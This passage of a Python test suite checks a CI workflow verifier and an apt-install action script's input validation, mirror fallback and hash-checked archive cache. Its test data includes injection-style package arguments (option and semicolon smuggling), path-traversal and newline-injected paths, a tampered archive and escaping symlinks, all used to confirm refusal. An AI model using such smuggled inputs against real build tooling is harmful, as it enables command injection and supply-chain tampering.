    "src/shared/f.txt": "data\n",
    "src/other/Cargo.toml": '[package]\nname = "other"\n',
    "src/other/src/lib.rs": "pub fn g() {}\n",
}
_SC_WF = """\
on: pull_request
jobs:
  changes:
    runs-on: ubuntu-latest
    steps:
      - run: echo classify
  asan:
    needs: changes
    if: needs.changes.outputs.emit != 'false' || github.event_name != 'pull_request'
    runs-on: ubuntu-latest
    steps:
      - run: cargo +nightly --locked test -p rt
"""
_SC_SCOPE = ("src/rt/**", "src/dx/**", "src/shared/**")


class TestScopedPackageCoverage(unittest.TestCase):
    """Check 16: a path-scoped job's scope covers its packages' closure."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.repo = self._tmp.name
        self.files = dict(_SC_FILES)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, wf: str = _SC_WF, scope: tuple[str, ...] = _SC_SCOPE) -> list[str]:
        for rel, text in self.files.items():
            _write(os.path.join(self.repo, rel), text)
        _write(os.path.join(self.repo, ".github", "workflows", "ci.yml"), wf)
        errors: list[str] = []
        with mock.patch.dict(verify_manifest.change_class.SCOPES, {"emit": scope}):
            check_scoped_package_coverage(_load(os.path.join(self.repo, ".github"), errors), errors, tracked=sorted(self.files))
        return errors

    def assertRefused(self, needle: str, **kw: object) -> None:
        errors = self.errors(**kw)  # type: ignore[arg-type]
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def test_covering_scope_passes(self) -> None:
        self.assertEqual(self.errors(), [])

    def test_repo_workflows_pass(self) -> None:
        errors: list[str] = []
        check_scoped_package_coverage(_load(verify_manifest.REPO_ROOT, errors), errors)
        self.assertEqual(errors, [])

    def test_uncovered_path_dependency_refused(self) -> None:
        self.assertRefused("src/dx/src/lib.rs", scope=("src/rt/**", "src/shared/**"))

    def test_uncovered_dev_dependency_refused(self) -> None:
        # Cargo.lock lists dev-dependencies too; a test build compiles them.
        self.assertRefused("src/dx/Cargo.toml", scope=("src/rt/**", "src/shared/**"))

    def test_uncovered_parent_literal_read_refused(self) -> None:
        self.assertRefused("src/shared/f.txt", scope=("src/rt/**", "src/dx/**"))

    def test_bare_ancestor_literal_is_not_a_read(self) -> None:
        # `"../.."` names no file; `src/other` stays out of the closure.
        self.assertEqual(self.errors(), [])

    def test_whole_workspace_selection_refused(self) -> None:
        self.assertRefused("selects the whole workspace", wf=_SC_WF.replace("-p rt", "--workspace"))

    def test_package_pattern_refused(self) -> None:
        self.assertRefused("cannot resolve", wf=_SC_WF.replace("-p rt", "-p 'r*'"))

    def test_every_package_spelling_is_read(self) -> None:
        for spec in ("--package rt", "--package=rt", "-prt", "-p=rt", "-p rt@0.1.0"):
            with self.subTest(spec=spec):
                self.assertRefused("src/dx/src/lib.rs", wf=_SC_WF.replace("-p rt", spec), scope=("src/rt/**", "src/shared/**"))

    def test_valued_global_flag_is_skipped(self) -> None:
        wf = _SC_WF.replace("cargo +nightly --locked test", "cargo --frozen --config k=v -Z x -q test")
        self.assertRefused("src/dx/src/lib.rs", wf=wf, scope=("src/rt/**", "src/shared/**"))

    def test_unknown_package_refused(self) -> None:
        self.assertRefused("not a path package", wf=_SC_WF.replace("-p rt", "-p nope"))

    def test_directory_selection_is_read(self) -> None:
        narrow = ("src/rt/**", "src/shared/**")
        for run in (
            "cargo -C src/rt test",
            "cargo test --manifest-path src/rt/Cargo.toml",
            "cd src/rt && cargo +nightly test",
            "cd src && cargo test --manifest-path rt/Cargo.toml",
        ):
            with self.subTest(run=run):
                self.assertRefused("src/dx/src/lib.rs", wf=_SC_WF.replace("cargo +nightly --locked test -p rt", run), scope=narrow)
        wd = _SC_WF.replace("      - run: cargo +nightly --locked test -p rt\n", "      - working-directory: src/rt\n        run: cargo test\n")
        self.assertRefused("src/dx/src/lib.rs", wf=wd, scope=narrow)

    def test_bare_root_or_bin_selection_refused(self) -> None:
        self.assertRefused("selects the whole workspace", wf=_SC_WF.replace(" -p rt", ""))
        self.assertRefused("by `--bin` alone", wf=_SC_WF.replace("-p rt", "--bin rt"))

    def test_unreadable_cargo_command_refused(self) -> None:
        self.assertRefused("is not one this check reads", wf=_SC_WF.replace("-p rt", "-p rt --frobnicate"))
        self.assertRefused("a cargo alias", wf=_SC_WF.replace("test -p rt", "tst -p rt"))

    def test_yaml_workflow_is_read(self) -> None:
        for rel, text in self.files.items():
            _write(os.path.join(self.repo, rel), text)
        _write(os.path.join(self.repo, ".github", "workflows", "extra.yaml"), _SC_WF.replace("-p rt", "--workspace"))
        errors = self.errors()
        self.assertTrue(any("extra.yaml" in e and "selects the whole workspace" in e for e in errors), errors)

    def test_registry_package_refused(self) -> None:
        self.assertRefused("not a path package", wf=_SC_WF.replace("-p rt", "-p serde"))

    def test_duplicate_manifest_name_refused(self) -> None:
        self.files["src/copy/Cargo.toml"] = '[package]\nname = "rt"\n'
        self.assertRefused("declared by two manifests")

    def test_missing_lock_refused(self) -> None:
        del self.files["Cargo.lock"]
        self.assertRefused("root Cargo.lock")

    def test_code_scoped_job_is_not_narrow(self) -> None:
        wf = _SC_WF.replace("outputs.emit", "outputs.code")
        self.assertEqual(self.errors(wf=wf, scope=()), [])

    def test_prose_under_a_crate_never_counts(self) -> None:
        with mock.patch.object(verify_manifest.change_class, "PROSE_FILES", frozenset({"src/dx/NOTES.md"})):
            self.files["src/dx/NOTES.md"] = "x\n"
            self.assertEqual(self.errors(scope=("src/rt/**", "src/shared/**", "src/dx/src/**", "src/dx/Cargo.toml")), [])



_APT_WF = """\
on: pull_request
jobs:
  jail:
    runs-on: ubuntu-latest
    steps:
      - uses: ./.github/actions/apt-install
        with:
          packages: bubblewrap
      - run: {run}
"""
_APT_ACTION = """\
name: x
description: x
runs:
  using: composite
  steps:
    - shell: bash
      run: {run}
"""


class TestAptOnePath(unittest.TestCase):
    """Check 27: every apt package install runs the one apt action."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = self._tmp.name

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, wf_run: str = "bwrap --version", action_run: str = "true", apt_run: str = "sudo apt-get install -y x") -> list[str]:
        _write(os.path.join(self.root, "workflows", "ci.yml"), _APT_WF.format(run=wf_run))
        _write(os.path.join(self.root, "actions", "other", "action.yml"), _APT_ACTION.format(run=action_run))
        _write(os.path.join(self.root, "actions", "apt-install", "action.yml"), _APT_ACTION.format(run=apt_run))
        errors: list[str] = []
        check_apt_one_path(_load(self.root, errors), errors)
        return errors

    def test_control_passes(self) -> None:
        # The apt action itself runs apt; other runs naming apt paths and
        # sibling tools pass.
        self.assertEqual(self.errors(), [])
        for run in ("apt-cache policy bubblewrap", "cat /etc/apt/apt-mirrors.txt", "echo adapt-get aptly"):
            with self.subTest(run=run):
                self.assertEqual(self.errors(wf_run=run, action_run=run), [])

    def test_repo_passes(self) -> None:
        errors: list[str] = []
        check_apt_one_path(_load(verify_manifest.REPO_ROOT, errors), errors)
        self.assertEqual(errors, [])

    def test_bare_install_refused(self) -> None:
        errors = self.errors(wf_run="sudo apt-get update && sudo apt-get install -y ripgrep")
        self.assertTrue(any("check 27: workflows/ci.yml job 'jail' step 2 runs apt" in e for e in errors), errors)

    def test_every_spelling_refused(self) -> None:
        for run in (
            "sudo apt-get -y install bubblewrap",
            "sudo apt install -y bubblewrap",
            "/usr/bin/apt-get install -y x",
            "sudo timeout 60 aptitude install -y x",
            'sudo ap""t-get install -y x',
            "sudo 'apt-get' install -y x",
            "apt-get update",
        ):
            with self.subTest(run=run):
                errors = self.errors(wf_run=repr(run))
                self.assertTrue(any("check 27: workflows/ci.yml" in e for e in errors), errors)
                errors = self.errors(action_run=repr(run))
                self.assertTrue(any("check 27: actions/other/action.yml composite steps step 1 runs apt" in e for e in errors), errors)

    def test_unreadable_action_refused(self) -> None:
        _write(os.path.join(self.root, "actions", "broken", "action.yml"), "runs: [\n")
        errors = self.errors()
        self.assertTrue(any("check 27: cannot read" in e for e in errors), errors)


class TestAptInstallScript(unittest.TestCase):
    """The apt action's own `run` text, executed with `sudo` stubbed (an apt
    or dpkg command exits `rc`; the mirror edit runs for real on source files
    under a scratch `/etc/apt`; the signed listing prints `uris`): it refuses
    every input it cannot pass to apt as written, repoints each failed attempt
    to the next mirror and names each file it repointed, warns with the hosts
    it found when an attempt has nothing to repoint, keeps a cached archive
    only when its name, size and SHA-256 or SHA-512 match the signed listing,
    kills a command that ignores its cap's stop, and fails when every attempt
    fails. Every apt command reads only the Ubuntu source files, linked into a
    fresh directory (`SOURCES` in the recorded lines), never the image's other
    sources."""

    _OPTS = (
        "-o Acquire::Retries=3 -o Acquire::http::Timeout=30 -o Acquire::https::Timeout=30"
        " -o Dir::Etc::sourcelist=SOURCES/sources.list -o Dir::Etc::sourceparts=SOURCES/parts"
        " -o APT::Get::List-Cleanup=false"
    )
    _CAP = "timeout -k 30 360"
    # A runner's mirror list and deb822 sources, as the Ubuntu runner images
    # ship them (the mirror host varies with the provider).
    _SOURCES = {
        "apt-mirrors.txt": "http://us-east-2.ec2.archive.ubuntu.com/ubuntu/\tpriority:1\nhttps://archive.ubuntu.com/ubuntu/\tpriority:2\n",
        "sources.list.d/ubuntu.sources": "Types: deb\nURIs: http://security.ubuntu.com/ubuntu/\nSuites: noble-security\n",
    }
    # The runner image's Ubuntu deb822 source, which reads its mirrors from
    # `apt-mirrors.txt`; a run with no `sources` named plants it alone.
    _RUNNER_SOURCES = {
        "sources.list.d/ubuntu.sources": (
            "Types: deb\nURIs: mirror+file:/etc/apt/apt-mirrors.txt\nSuites: noble noble-updates\n"
            "Components: main universe\nSigned-By: /usr/share/keyrings/ubuntu-archive-keyring.gpg\n"
        ),
    }
    # A runner image's third-party sources beside the Ubuntu ones, one of them
    # the source whose update answers 403 / "is no longer signed".
    _THIRD_PARTY = {
        "sources.list.d/microsoft-prod.list": "deb [arch=amd64] https://packages.microsoft.com/ubuntu/26.04/prod resolute main\n",
        "sources.list.d/azure-cli.sources": "Types: deb\nURIs: https://packages.microsoft.com/repos/azure-cli/\nSuites: resolute\n",
    }
    # The runner's `/etc/apt/apt-mirrors.txt` on the Azure-hosted image: the
    # 144-byte `Mirrorlist` its apt update fetches, as the runner image's apt
    # source setup writes it.
    _AZURE_MIRRORS = (
        "http://azure.archive.ubuntu.com/ubuntu/\tpriority:1\n"
        "https://archive.ubuntu.com/ubuntu/\tpriority:2\n"
        "https://security.ubuntu.com/ubuntu/\tpriority:3\n"
    )

    def run_script(
        self,
        packages: str,
        archives: str = "",
        recommends: str = "false",
        rc: int = 0,
        lc_all: str = "en_US.UTF-8",
        sources: dict[str, str] | None = None,
        hang: bool = False,
        script: str | None = None,
        uris: str = "",
        uris_rc: int = 0,
        debs: dict[str, bytes | None] | None = None,
        runner_temp: str = "{tmp}",
    ) -> tuple[int, list[str]]:
        """Exit status and recorded `sudo` argv lines; `{tmp}` in `archives`
        and `runner_temp` is a writable scratch directory. `/etc/apt/` in the
        script reads a scratch directory holding `sources`, so the host's own
        apt sources are never read or edited. `hang` runs each capped command,
        its durations cut to one second, as a process that ignores the stop
        signal. The signed listing (`--print-uris`) prints `uris` and exits
        `uris_rc`. `debs` are planted in `archives` before the run (`None`
        plants a directory); `self.left` names what is left there after.
        `sources` defaults to `_RUNNER_SOURCES`; `self.source_links` maps each
        entry of the linked source directory to its link target."""
        if sources is None:
            sources = self._RUNNER_SOURCES
        if script is None:
            doc = verify_manifest._read_action(os.path.join(_RT_REPO, ".github", "actions", "apt-install", "action.yml"))
            script = doc["runs"]["steps"][0]["run"]
        with tempfile.TemporaryDirectory() as tmp:
            etc = os.path.join(tmp, "etc", "apt")
            os.makedirs(os.path.join(etc, "sources.list.d"))
            archives = archives.replace("{tmp}", tmp)
            for name, content in (debs or {}).items():
                os.makedirs(archives, exist_ok=True)
                if content is None:
                    os.makedirs(os.path.join(archives, name))
                else:
                    with open(os.path.join(archives, name), "wb") as f:
                        f.write(content)
            uris_file = os.path.join(tmp, "uris.txt")
            with open(uris_file, "w", encoding="utf-8") as f:
                f.write(uris)
            for name, text in (sources or {}).items():
                with open(os.path.join(etc, name), "w", encoding="utf-8") as f:
                    f.write(text)
            self.etc = etc
            script = script.replace("/etc/apt/", etc + "/")
            log = os.path.join(tmp, "sudo.log")
            stub = os.path.join(tmp, "sudo")
            with open(stub, "w", encoding="utf-8") as f:
                f.write(
                    "#!/bin/bash\n"
                    'printf \'%s\\n\' "$*" >> "$SUDO_LOG"\n'
                    'if [ "$1" = sed ]; then exec "$@"; fi\n'
                    '[ "$1" = timeout ] || exit 0\n'
                    'if [[ " $* " == *" --print-uris "* ]]; then cat "$SUDO_URIS"; exit "$SUDO_URIS_RC"; fi\n'
                    'if [ -n "$SUDO_HANG" ]; then\n'
                    "  shift\n"
                    "  pre=()\n"
                    '  while [[ "$1" == -* ]]; do pre+=("$1" 1); shift 2; done\n'
                    "  exec timeout \"${pre[@]}\" 1 bash -c 'trap \"\" TERM; sleep 20'\n"
                    "fi\n"
                    'exit "$SUDO_RC"\n'
                )
            os.chmod(stub, 0o755)
            env = {
                "PATH": tmp + os.pathsep + os.environ.get("PATH", ""),
                "SUDO_LOG": log,
                "SUDO_RC": str(rc),
                "SUDO_HANG": "1" if hang else "",
                "SUDO_URIS": uris_file,
                "SUDO_URIS_RC": str(uris_rc),
                "LC_ALL": lc_all,
                "APT_PACKAGES": packages,
                "APT_ARCHIVES": archives,
                "APT_NO_RECOMMENDS": recommends,
                "RUNNER_TEMP": runner_temp.replace("{tmp}", tmp),
            }
            done = subprocess.run(["bash", "-c", script], env=env, capture_output=True, text=True, timeout=60, check=False)
            self.stdout, self.stderr = done.stdout, done.stderr
            self.left = sorted(os.listdir(archives)) if archives and os.path.isdir(archives) else []
            self.source_links = {}
            temp = env["RUNNER_TEMP"]
            for made in sorted(os.listdir(temp)) if os.path.isabs(temp) and os.path.isdir(temp) else []:
                if made.startswith("apt-sources."):
                    for walked, dirs, files in os.walk(os.path.join(temp, made)):
                        for entry in dirs + files:
                            path = os.path.join(walked, entry)
                            rel = os.path.relpath(path, os.path.join(temp, made))
                            self.source_links[rel] = os.readlink(path) if os.path.islink(path) else "directory"
            self.edited = {}
            for name in (sources or {}):
                with open(os.path.join(etc, name), encoding="utf-8") as f:
                    self.edited[name] = f.read()
            calls = open(log, encoding="utf-8").read().splitlines() if os.path.exists(log) else []
        calls = [re.sub(r"/[^\s=]*/apt-sources\.[A-Za-z0-9]{6}", "SOURCES", c) for c in calls]
        return done.returncode, calls

    def test_apt_reads_only_the_ubuntu_source_files(self) -> None:
        # The image's third-party sources sit beside the Ubuntu ones; the
        # linked directory names only the Ubuntu files, and every apt command
        # reads that directory, never `/etc/apt/sources.list.d`.
        ubuntu = {"sources.list": "deb http://archive.ubuntu.com/ubuntu/ resolute main\n", **self._RUNNER_SOURCES}
        for sources, links in (
            ({**ubuntu, **self._THIRD_PARTY}, {"sources.list": "sources.list", "parts/ubuntu.sources": "sources.list.d/ubuntu.sources"}),
            ({**self._RUNNER_SOURCES, **self._THIRD_PARTY}, {"parts/ubuntu.sources": "sources.list.d/ubuntu.sources"}),
            ({"sources.list": ubuntu["sources.list"], **self._THIRD_PARTY}, {"sources.list": "sources.list"}),
        ):
            with self.subTest(sources=sorted(sources)):
                with tempfile.TemporaryDirectory() as archives:
                    code, calls = self.run_script("bubblewrap", archives=archives, sources=sources)
                self.assertEqual(code, 0, self.stderr)
                self.assertEqual(
                    self.source_links,
                    {"parts": "directory", **{k: os.path.join(self.etc, v) for k, v in links.items()}},
                )
                apt = [c for c in calls if " apt-get " in c]
                self.assertEqual(len(apt), 3, calls)
                for call in apt:
                    self.assertIn(f" apt-get {self._OPTS} ", call)
                    self.assertNotIn("/etc/apt", call)
                    self.assertNotIn(self.etc, call)

    def test_no_ubuntu_source_file_refused(self) -> None:
        # With neither Ubuntu source file there is nothing to install from;
        # the image's third-party sources are never read in their place.
        for sources in (self._THIRD_PARTY, {"apt-mirrors.txt": self._AZURE_MIRRORS, **self._THIRD_PARTY}, {}):
            with self.subTest(sources=sorted(sources)):
                code, calls = self.run_script("bubblewrap", sources=sources)
                self.assertNotEqual(code, 0)
                self.assertEqual(calls, [])
                self.assertIn("so there is no Ubuntu source to install from", self.stderr)
                self.assertEqual(self.source_links, {})

    def test_control_installs(self) -> None:
        with tempfile.TemporaryDirectory() as archives:
            code, calls = self.run_script("bubblewrap python3", archives=archives, recommends="true")
        self.assertEqual(code, 0, self.stderr)
        self.assertEqual(len(calls), 4, calls)
        self.assertEqual(calls[:2], [f"{self._CAP} dpkg --configure -a", f"{self._CAP} apt-get {self._OPTS} update"])
        # The listing asks for SHA-256 and lists into a fresh empty archive
        # directory, so it names every archive the install needs, never only
        # the ones the cache lacks.
        self.assertRegex(
            calls[2],
            "^"
            + re.escape(f"{self._CAP} apt-get {self._OPTS} -y --no-install-recommends -o Acquire::ForceHash=SHA256 -o Dir::Cache::archives=")
            + r"/\S+/apt-listing\.[A-Za-z0-9]{6} "
            + re.escape("--print-uris install bubblewrap python3")
            + "$",
        )
        self.assertNotIn(archives, calls[2])
        self.assertEqual(
            calls[3],
            f"{self._CAP} apt-get {self._OPTS} -y --no-install-recommends -o Dir::Cache::archives={archives} install bubblewrap python3",
        )

    def test_unpassable_input_refused(self) -> None:
        for packages, archives, recommends in (
            ("", "", "false"),
            ("   ", "", "false"),
            ("bubblewrap\n-o evil", "", "false"),
            ("bubblewrap -o", "", "false"),
            ("-y", "", "false"),
            ("Bubblewrap", "", "false"),
            ("caf\u00e9", "", "false"),
            ("a;b", "", "false"),
            ("x", "", "yes"),
            ("x", "relative/dir", "false"),
            ("x", "{tmp}/../escaped", "false"),
            ("x", "{tmp}/./x", "false"),
            ("x", "/tmp/a b", "false"),
            ("x", "/tmp/x\n/etc", "false"),
            ("x", "/tmp/x/", "false"),
        ):
            with self.subTest(packages=packages, archives=archives, recommends=recommends):
                code, calls = self.run_script(packages, archives, recommends)
                self.assertNotEqual(code, 0)
                self.assertEqual(calls, [])

    def test_unlistable_runner_temp_refused(self) -> None:
        # A cached archive directory needs a place to list the signed index
        # into; without one the install is refused before any apt command.
        for runner_temp in ("", "relative", "{tmp}/absent", "{tmp}/a b"):
            with self.subTest(runner_temp=runner_temp):
                code, calls = self.run_script("x", archives="{tmp}/archives", runner_temp=runner_temp)
                self.assertNotEqual(code, 0)
                self.assertEqual(calls, [])
                self.assertIn("RUNNER_TEMP must be an existing absolute directory", self.stderr)

    def test_every_attempt_failing_fails(self) -> None:
        code, calls = self.run_script("bubblewrap", rc=1)
        self.assertNotEqual(code, 0)
        self.assertEqual([c for c in calls if "dpkg --configure -a" in c], [f"{self._CAP} dpkg --configure -a"] * 3)

    def test_each_failed_attempt_repoints_to_the_next_mirror(self) -> None:
        code, _calls = self.run_script("bubblewrap", rc=1, sources=self._SOURCES)
        self.assertNotEqual(code, 0)
        mirrors = f"{self.etc}/apt-mirrors.txt"
        deb822 = f"{self.etc}/sources.list.d/ubuntu.sources"
        self.assertEqual(
            [line for line in self.stdout.splitlines() if "repoints" in line],
            [
                f"apt attempt 2 repoints {mirrors} to archive.ubuntu.com",
                f"apt attempt 2 repoints {deb822} to archive.ubuntu.com",
                f"apt attempt 3 repoints {mirrors} to mirrors.edge.kernel.org",
                f"apt attempt 3 repoints {deb822} to mirrors.edge.kernel.org",
            ],
        )
        self.assertEqual(
            self.edited,
            {
                "apt-mirrors.txt": "http://mirrors.edge.kernel.org/ubuntu/\tpriority:1\nhttps://mirrors.edge.kernel.org/ubuntu/\tpriority:2\n",
                "sources.list.d/ubuntu.sources": "Types: deb\nURIs: http://mirrors.edge.kernel.org/ubuntu/\nSuites: noble-security\n",
            },
        )
        self.assertNotIn("::warning::", self.stdout)
        self.assertIn("every mirror failed", self.stderr)

    def test_attempt_with_nothing_to_repoint_warns(self) -> None:
        # An arm64 runner's sources name ports.ubuntu.com, which no fallback
        # mirror serves, and an unknown provider's host matches no Ubuntu
        # archive role: the attempt says so, naming the hosts it found,
        # instead of claiming a repoint.
        ports = {"sources.list.d/ubuntu.sources": "URIs: http://ports.ubuntu.com/ubuntu-ports/\n"}
        unknown = {"apt-mirrors.txt": "http://mirror.example.net/ubuntu/\tpriority:1\n", **ports}
        for sources, hosts in ((self._RUNNER_SOURCES, "none"), (ports, "ports.ubuntu.com"), (unknown, "mirror.example.net ports.ubuntu.com")):
            with self.subTest(sources=sources):
                code, _calls = self.run_script("bubblewrap", rc=1, sources=sources)
                self.assertNotEqual(code, 0)
                self.assertNotIn("repoints", self.stdout)
                self.assertEqual(
                    [line for line in self.stdout.splitlines() if line.startswith("::warning::")],
                    [
                        f"::warning::apt-install: attempt {n} found no Ubuntu archive or security source to repoint (source hosts: {hosts}), so it retries the same mirrors"
                        for n in (2, 3)
                    ],
                )
                self.assertEqual(self.edited, sources)

    def test_runner_mirror_lists_are_repointed(self) -> None:
        # The mirror host varies with the provider; each runner list is
        # repointed whole, and no warning claims the fallback did nothing.
        ec2 = self._SOURCES["apt-mirrors.txt"]
        for mirrors in (self._AZURE_MIRRORS, ec2):
            with self.subTest(mirrors=mirrors):
                code, _calls = self.run_script("bubblewrap", rc=1, sources={**self._RUNNER_SOURCES, "apt-mirrors.txt": mirrors})
                self.assertNotEqual(code, 0)
                self.assertEqual(
                    [line for line in self.stdout.splitlines() if "repoints" in line],
                    [f"apt attempt {n} repoints {self.etc}/apt-mirrors.txt to {m}" for n, m in ((2, "archive.ubuntu.com"), (3, "mirrors.edge.kernel.org"))],
                )
                self.assertNotIn("::warning::", self.stdout)
                self.assertNotIn(".archive.ubuntu.com", self.edited["apt-mirrors.txt"])
                self.assertNotIn("security.ubuntu.com", self.edited["apt-mirrors.txt"])

    # A cached archive set: name -> content. The signed listing below names
    # each with the size and hash the archive the index vouches for has.
    _GOOD = b"good archive bytes"
    _ARCHIVES = {
        "gir1.2-atk-1.0_2.60.4-0ubuntu0.1_amd64v3.deb": _GOOD,
        "vim-gui-common_2%3a8.2.3995-1ubuntu2.36_all.deb": b"epoch archive",
        "rake_13.0.6-2_all.deb": b"sha512 archive",
        "at_3.2.5-1ubuntu1_amd64.deb": b"tampered bytes!!!!",
        "ruby3.0_3.0.2-7ubuntu2.13_amd64.deb": b"md5 listed",
        "stale_1.0-1_amd64.deb": b"no longer listed",
        "libruby3.0_3.0.2-7ubuntu2.13_amd64.deb": b"listed twice",
    }

    def _listing(self) -> str:
        """`apt-get --print-uris` output with `-o Acquire::ForceHash=SHA256`
        in the shape apt prints it (its progress lines, then one
        `'<uri>' <file> <size> <TYPE>:<hex>` line per archive), with sizes
        and hashes computed over `_ARCHIVES`."""
        good = self._GOOD
        tampered_source = b"original bytes!!!!"
        self.assertEqual(len(tampered_source), len(self._ARCHIVES["at_3.2.5-1ubuntu1_amd64.deb"]))
        epoch = self._ARCHIVES["vim-gui-common_2%3a8.2.3995-1ubuntu2.36_all.deb"]
        sha512 = self._ARCHIVES["rake_13.0.6-2_all.deb"]
        md5 = self._ARCHIVES["ruby3.0_3.0.2-7ubuntu2.13_amd64.deb"]
        twice = self._ARCHIVES["libruby3.0_3.0.2-7ubuntu2.13_amd64.deb"]
        pool = "http://azure.archive.ubuntu.com/ubuntu/pool/main"
        return (
            "Reading package lists...\n"
            "Building dependency tree...\n"
            "Reading state information...\n"
            "0 upgraded, 7 newly installed, 0 to remove and 32 not upgraded.\n"
            "Need to get 63.2 MB of archives.\n"
            f"'{pool}/a/atk1.0/gir1.2-atk-1.0_2.60.4-0ubuntu0.1_amd64v3.deb' gir1.2-atk-1.0_2.60.4-0ubuntu0.1_amd64v3.deb {len(good)} SHA256:{hashlib.sha256(good).hexdigest()}\n"
            f"'{pool}/v/vim/vim-gui-common_8.2.3995-1ubuntu2.36_all.deb' vim-gui-common_2%3a8.2.3995-1ubuntu2.36_all.deb {len(epoch)} SHA256:{hashlib.sha256(epoch).hexdigest()}\n"
            f"'{pool}/r/rake/rake_13.0.6-2_all.deb' rake_13.0.6-2_all.deb {len(sha512)} SHA512:{hashlib.sha512(sha512).hexdigest()}\n"
            f"'{pool}/a/at/at_3.2.5-1ubuntu1_amd64.deb' at_3.2.5-1ubuntu1_amd64.deb {len(tampered_source)} SHA256:{hashlib.sha256(tampered_source).hexdigest()}\n"
            f"'{pool}/r/ruby3.0/ruby3.0_3.0.2-7ubuntu2.13_amd64.deb' ruby3.0_3.0.2-7ubuntu2.13_amd64.deb {len(md5)} MD5Sum:{hashlib.md5(md5).hexdigest()}\n"
            f"'{pool}/r/ruby3.0/libruby3.0_3.0.2-7ubuntu2.13_amd64.deb' libruby3.0_3.0.2-7ubuntu2.13_amd64.deb {len(twice)} SHA256:{hashlib.sha256(twice).hexdigest()}\n"
            f"'{pool}/r/ruby3.0/libruby3.0_3.0.2-7ubuntu2.13_amd64.deb' libruby3.0_3.0.2-7ubuntu2.13_amd64.deb {len(twice)} SHA256:{hashlib.sha256(b'other').hexdigest()}\n"
            f"'{pool}/u/unparsed/unparsed_1_amd64.deb' unparsed_1_amd64.deb\n"
        )

    def test_cached_archives_kept_only_when_the_signed_listing_vouches(self) -> None:
        code, calls = self.run_script("libwebkit2gtk-4.1-dev", archives="{tmp}/archives", uris=self._listing(), debs=self._ARCHIVES)
        self.assertEqual(code, 0, self.stderr)
        # Kept: a variant-named archive, an epoch (`%3a`) name and a SHA-512
        # entry, each matching. Removed: a same-size tampered archive, an
        # MD5-only entry (a hash type it does not trust), an unlisted one and
        # one listed twice with two hashes.
        self.assertEqual(
            self.left,
            ["gir1.2-atk-1.0_2.60.4-0ubuntu0.1_amd64v3.deb", "partial", "rake_13.0.6-2_all.deb", "vim-gui-common_2%3a8.2.3995-1ubuntu2.36_all.deb"],
        )
        warnings = [line for line in self.stdout.splitlines() if line.startswith("::warning::")]
        self.assertEqual(
            warnings,
            [
                "::warning::apt-install: 1 archive lines of the signed listing did not parse, so no cached copy of them is kept",
                *(
                    f"::warning::apt-install: cached {n} does not match the signed index, so it is removed and fetched again"
                    for n in ("at_3.2.5-1ubuntu1_amd64.deb", "libruby3.0_3.0.2-7ubuntu2.13_amd64.deb", "ruby3.0_3.0.2-7ubuntu2.13_amd64.deb")
                ),
            ],
        )
        self.assertIn("apt attempt 1 keeps 3 cached archives the signed index lists and removes 4", self.stdout)
        self.assertTrue(calls[-1].endswith("install libwebkit2gtk-4.1-dev"), calls)

    def test_skipped_hash_comparison_keeps_the_tampered_archive(self) -> None:
        # Mutation check: with the hash comparison removed, the same-size
        # tampered archive survives, so the test above discriminates.
        doc = verify_manifest._read_action(os.path.join(_RT_REPO, ".github", "actions", "apt-install", "action.yml"))
        script = doc["runs"]["steps"][0]["run"]
        compare = '"${actual%% *}" == "$digest"'
        self.assertEqual(script.count(compare), 1)
        code, _calls = self.run_script(
            "x", archives="{tmp}/archives", uris=self._listing(), debs=self._ARCHIVES, script=script.replace(compare, "-n $digest")
        )
        self.assertEqual(code, 0, self.stderr)
        self.assertIn("at_3.2.5-1ubuntu1_amd64.deb", self.left)

    def test_symlinked_cached_archive_removed(self) -> None:
        with tempfile.TemporaryDirectory() as outside:
            target = os.path.join(outside, "real.deb")
            with open(target, "wb") as f:
                f.write(self._GOOD)
            name = "gir1.2-atk-1.0_2.60.4-0ubuntu0.1_amd64v3.deb"
            listing = self._listing()
            with tempfile.TemporaryDirectory() as tmp:
                archives = os.path.join(tmp, "archives")
                os.makedirs(archives)
                os.symlink(target, os.path.join(archives, name))
                code, _calls = self.run_script("x", archives=archives, uris=listing)
            self.assertEqual(code, 0, self.stderr)
            self.assertEqual(self.left, ["partial"])
            self.assertTrue(os.path.isfile(target))

    def test_unlisted_entry_of_any_extension_removed(self) -> None:
        # apt names a cached archive after the index's file extension, so a
        # cached entry not spelled `*.deb` is checked like any other: only
        # apt's own `partial` directory and `lock` file stay unlisted.
        debs: dict[str, bytes | None] = {
            "gir1.2-atk-1.0_2.60.4-0ubuntu0.1_amd64v3.deb": self._GOOD,
            "at_3.2.5-1ubuntu1_amd64.udeb": b"original bytes!!!!",
            "notes.txt": b"x",
            "lock": b"",
        }
        code, _calls = self.run_script("x", archives="{tmp}/archives", uris=self._listing(), debs=debs)
        self.assertEqual(code, 0, self.stderr)
        self.assertEqual(self.left, ["gir1.2-atk-1.0_2.60.4-0ubuntu0.1_amd64v3.deb", "lock", "partial"])
        self.assertIn("keeps 1 cached archives the signed index lists and removes 2", self.stdout)

    def test_symlinked_partial_and_lock_removed(self) -> None:
        with tempfile.TemporaryDirectory() as outside, tempfile.TemporaryDirectory() as tmp:
            archives = os.path.join(tmp, "archives")
            os.makedirs(archives)
            os.symlink(outside, os.path.join(archives, "partial"))
            os.symlink(os.path.join(outside, "lock"), os.path.join(archives, "lock"))
            code, _calls = self.run_script("x", archives=archives, uris=self._listing())
            self.assertEqual(code, 0, self.stderr)
            # apt needs a real `partial` directory beside the archives, so the
            # filter makes one again after removing the planted link.
            self.assertEqual(self.left, ["partial"])
            self.assertEqual(os.listdir(outside), [])
            self.assertTrue(os.path.isdir(os.path.join(archives, "partial")) and not os.path.islink(os.path.join(archives, "partial")))

    def test_partial_not_a_directory_replaced(self) -> None:
        # A cached `partial` that is a file or a socket is removed like any
        # unlisted entry and apt gets a real directory in its place, never a
        # step that dies on the stale entry.
        for kind in ("file", "socket"):
            with self.subTest(kind=kind), tempfile.TemporaryDirectory() as tmp:
                archives = os.path.join(tmp, "archives")
                os.makedirs(archives)
                partial = os.path.join(archives, "partial")
                if kind == "file":
                    with open(partial, "wb") as f:
                        f.write(b"x")
                else:
                    sock = socket.socket(socket.AF_UNIX)
                    sock.bind(partial)
                    sock.close()
                code, calls = self.run_script("x", archives=archives, uris=self._listing())
                self.assertEqual(code, 0, self.stderr)
